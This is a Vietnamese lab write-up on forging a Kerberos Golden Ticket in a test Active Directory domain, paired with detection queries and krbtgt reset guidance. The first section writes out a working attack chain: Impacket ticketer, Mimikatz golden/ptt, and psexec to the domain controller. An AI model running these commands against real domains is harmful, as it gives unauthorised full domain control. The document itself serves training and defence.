# Phase 6 — Golden Ticket (T1558.001)

Bối cảnh: ở Phase 5 đã lấy được NTLM hash của `krbtgt` thông qua DCSync. Với hash này, ta
có thể **tự tạo ticket TGT hoàn toàn offline** — không cần hỏi DC, không cần mật khẩu.
Đây là bước cho quyền truy cập toàn domain và khó phát hiện nhất trong chuỗi.

## 1. Thực thi: tạo Golden Ticket trên Kali

Cần 3 thông số: **krbtgt NTLM hash**, **domain SID**, **tên domain**.

Lấy domain SID (từ bất kỳ user nào, không cần quyền admin):

```bash
impacket-lookupsid 'LAB.LOCAL/user01:PLAIN_TEXT' -dc-ip 10.10.10.134
```

krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<KRBTGT_NTLM_HASH>:::

Domain SID có thể lấy ngay từ SID của admin01 mà bạn đã thu được trong LSASS:

<DOMAIN_SID>-1110
                                  └──────────── domain SID

=> ĐỦ 3 YÊU CẦU ĐỂ THỰC HIỆN TẠO GOLDEN TICKET
KRBTGT NT hash  = <KRBTGT_NTLM_HASH>
Domain          = LAB.LOCAL
Domain SID      = <DOMAIN_SID>

![alt text](../images/image-19.png)

Tạo ticket với Impacket:

```bash
impacket-ticketer \
  -nthash '<KRBTGT_NTLM_HASH>' \
  -domain-sid '<DOMAIN_SID>' \
  -domain 'LAB.LOCAL' \
  admin01
```

File `.ccache` được tạo ra.  

![alt text](../images/image-20.png)


Nạp ticket vào Kerberos cache

```bash
export KRB5CCNAME=$PWD/admin01.ccache

klist #Kiểm tra
```
![alt text](../images/image-21.png)

Golden Ticket dùng Kerberos nên nên dùng hostname của DC thay vì IP.

```bash
echo '10.10.10.134 dc01.lab.local DC01' | sudo tee -a /etc/hosts
```
![alt text](../images/image-22.png)


Nếu muốn làm trực tiếp trên Windows (bằng Mimikatz):

```powershell
.\mimikatz.exe
privilege::debug
lsadump::sam
kerberos::golden /domain:lab.local /user:admin01 /rc4:<krbtgt_NTLM_hash> /sid:S-1-5-21-XXXXX-XXXXX-XXXXX
kerberos::ptt golden.kirbi
```

Dùng Golden Ticket để remote execution
```bash
impacket-psexec \
  -k -no-pass \
  'LAB.LOCAL/admin01@dc01.lab.local' \
  -dc-ip 10.10.10.134
```
-k        → dùng Kerberos credential cache
-no-pass  → không hỏi password
admin01   → principal trong ticket
dc01.lab.local → máy đích



> Golden Ticket được tạo offline bằng KRBTGT secret nên không có Event 4768 tương ứng với việc tạo TGT. Khi ticket được sử dụng, có thể xuất hiện 4769 và 4624 tùy luồng Kerberos/service access.


## 2. Detection

Golden Ticket được forge offline bằng KRBTGT hash nên quá trình forge không yêu cầu KDC cấp TGT, do đó không tạo ra Event 4768 tương ứng với thời điểm forge.

Khi Golden Ticket được sử dụng để truy cập một service Kerberos, có thể xuất hiện Event 4769 (TGS request), trong khi không tìm thấy 4768 tương ứng trong cùng khoảng thời gian.

Tuy nhiên, 4769 có nhưng 4768 không có chỉ là hunting indicator, không đủ để kết luận Golden Ticket. Có thể ticket đã được tạo/cached trước đó, request diễn ra trên DC khác, hoặc log 4768 không còn trong khoảng thời gian tìm kiếm.

Vì vậy cần kết hợp thêm source IP, username, Logon GUID/Logon ID và các hoạt động sau đó.

Detection: Remote Service Execution
Sau khi có Kerberos authentication, cần kiểm tra việc sử dụng quyền để thực hiện remote execution.

```bash 
index=main
(EventCode=4697 OR EventCode=7045) admin01
| table _time EventCode ComputerName
    Account_Name ServiceName
    Service_File_Name ImagePath
| sort _time
```

![alt text](../images/image-34.png)

```bash 
index=main
(EventCode=4697 OR EventCode=7045) 
| table _time EventCode ComputerName
    Account_Name ServiceName
    Service_File_Name ImagePath
| sort _time
```

![alt text](../images/image-35.png)


## 3. False positive và tuning

False positive chính: RC4 legacy, clock/timezone sai, event ingestion trễ, admin dùng jump host,
và ticket hợp lệ có lifetime do policy. Vì vậy cần kiểm tra ticket lifetime thực tế, host nguồn, account owner, DC đã ghi event, và tính toàn vẹn log trước khi kết luận.



**Điều kiện đủ để mở incident (không cần chờ thêm bằng chứng):**

1. `krbtgt` hash đã bị lộ qua DCSync (4662 từ nguồn không phải DC) **hoặc**
2. 4768 không kèm 4769 **và** tài khoản đó không có logon hợp lệ trong cùng khung thời gian.

Trước khi reset KRBTGT, phải chắc chắn log đủ tin cậy — vì nếu log rơi, bạn có thể bỏ sót
ticket đã được cấp mà không thấy 4768.

Nếu xác nhận KRBTGT compromise:

1. Cô lập host nguồn, bảo toàn log/forensic.
2. Reset password `krbtgt` lần 1.
3. Chờ replication hoàn tất trên mọi DC.
4. Reset lần 2 sau khi xác minh replication.
5. Reset các account/secret bị lộ, rà soát trust, service account và persistence.
6. Xác minh ticket cũ không còn được chấp nhận rồi mới khôi phục dịch vụ.

Vì sao reset **hai lần**: lần đầu chỉ thay đổi trên một DC. Nếu KDC cũ vẫn còn KRBTGT cũ
trong database, nó có thể cấp ticket hợp lệ bằng khóa cũ. Phải đợi replication đồng bộ rồi
mới reset lần hai trên toàn forest.

```powershell
# Lần 1
Set-ADAccountPassword -Identity krbtgt -Reset -NewPassword (Read-Host -AsSecureString)
# Xác minh replication đã đồng bộ
Get-ADDomainController -Filter * | ForEach-Object {
  Get-ADObject -Identity (Get-ADDomain).DistinguishedName -Server $_.Hostname -Properties msDS-ReplAttributeMetaData
}
# Lần 2
Set-ADAccountPassword -Identity krbtgt -Reset -NewPassword (Read-Host -AsSecureString)
```
